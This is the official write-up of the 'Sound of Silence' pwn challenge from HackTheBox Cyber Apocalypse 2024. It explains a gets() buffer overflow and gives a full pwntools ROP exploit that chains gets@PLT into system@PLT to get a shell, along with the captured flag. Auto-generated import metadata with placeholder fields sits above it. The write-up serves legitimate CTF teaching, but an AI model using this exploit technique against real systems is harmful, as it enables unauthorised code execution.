---
title: "README"
contest: "cyber-apocalypse-2024"
year: "2024"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "pwndbg> checksec → ~The Sound of Silence is mesmerising~"
key_payload: "from pwn import *"
one_liner: "README"
lesson: "|"
quality: "medium"
full_path: "cyber-apocalypse-2024-README.full.md"
meta_path: "cyber-apocalypse-2024-README.meta.md"
images_removed: true
images_removed_count: 1
schema_version: "v3.1.0-GitHub-Import"
summary: "README"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 5
images_count: 1
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/cyber-apocalypse-2024/blob/main/pwn/[Medium] Sound of Silence/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（cyber-apocalypse-2024）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: cyber-apocalypse-2024"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# README

![](assets/banner.png)



<img src="assets/htb.png" style="margin-left: 20px; zoom: 80%;" align=left />    	<font size="10">Sound of Silence</font>

​		28<sup>th</sup> January 2024 / Document No. DYY.102.XX

​		Prepared By: w3th4nds

​		Challenge Author(s): w3th4nds

​		Difficulty: <font color=green>Easy</font>

​		Classification: Official

 



# Synopsis

Sound of Silence is an easy difficulty challenge that features Buffer Overflow, calling the `gets` function to take as argument `system@PLT` and then enter there the string `bin0sh` to spawn shell. `ret2libc` or other techniques are not available because there is no function to print to `stdout`.

# Description

Navigate the shadows in a dimly lit room, silently evading detection as you strategize to outsmart your foes. Employ clever distractions to divert their attention, paving the way for your daring escape!

## Skills Required

- Basic `ROP`.

## Skills Learned

- Call `gets` with `system` as argument.

# Enumeration

First of all, we start with a `checksec`:  

```console
pwndbg> checksec
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

### Protections 🛡️

As we can see:

| Protection | Enabled  | Usage   | 
| :---:      | :---:    | :---:   |
| **Canary** | ❌       | Prevents **Buffer Overflows**  |
| **NX**     | ✅       | Disables **code execution** on stack |
| **PIE**    | ❌       | Randomizes the **base address** of the binary | 
| **RelRO**  | **Full** | Makes some binary sections **read-only** |

The program's interface 

```console
~The Sound of Silence is mesmerising~

>> aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
[1]    212434 segmentation fault (core dumped)  ./sound_of_silence
```

As we can see, the program is pretty straightforward. It asks for input and then it `SegFaults` after `40` bytes. This seems like a very easy challenge, but the tricky part is that there are no functions to print to `stdout` to leak any addresses and perform classic `ROP` techniques.

### Disassembly

Starting with `main()`:

```c
void main(void)

{
  char local_28 [32];
  
  system("clear && echo -n \'~The Sound of Silence is mesmerising~\n\n>> \'");
  gets(local_28);
  return;
}
```

The program is really simple. There is an obvious `Buffer Overflow` with `gets(local_28)`. The only other function we can use it `system`. 

### Exploitation Path

We will overwrite the `return address` with the address of `gets@PLT` and we will pass as argument the address of `system@PLT`. Then, whatever we enter, will be the argument of `system`. It's obvious that we will enter the string `/bin/sh` in there to spawn shell. The character `/` is converted so instead of this, we will use `0`. On the other hand, we can skip shell and just call `system("cat flag*");`. The same issues occurs so we use `cat glag*` instead.

# Solution

```python
#!/usr/bin/python3.8
from pwn import *
import warnings
import os
warnings.filterwarnings('ignore')
context.arch = 'amd64'
context.log_level = 'critical'

fname = './sound_of_silence' 

LOCAL = False

os.system('clear')

if LOCAL:
  print('Running solver locally..\n')
  r    = process(fname)
else:
  IP   = str(sys.argv[1]) if len(sys.argv) >= 2 else '0.0.0.0'
  PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 1337
  r    = remote(IP, PORT)
  print(f'Running solver remotely at {IP} {PORT}\n')

e = ELF(fname)

payload = flat({0x28: p64(e.plt.gets) + p64(e.plt.system)})

r.sendlineafter('>> ', payload)

r.sendline('cat glag*')

print(f'Flag --> {r.recvline_contains(b"HTB").strip().decode()}\n')
```

```console
Running solver remotely at 0.0.0.0 1337

Flag --> HTB{n0_n33d_4_l34k5_wh3n_u_h4v3_5y5t3m}
```
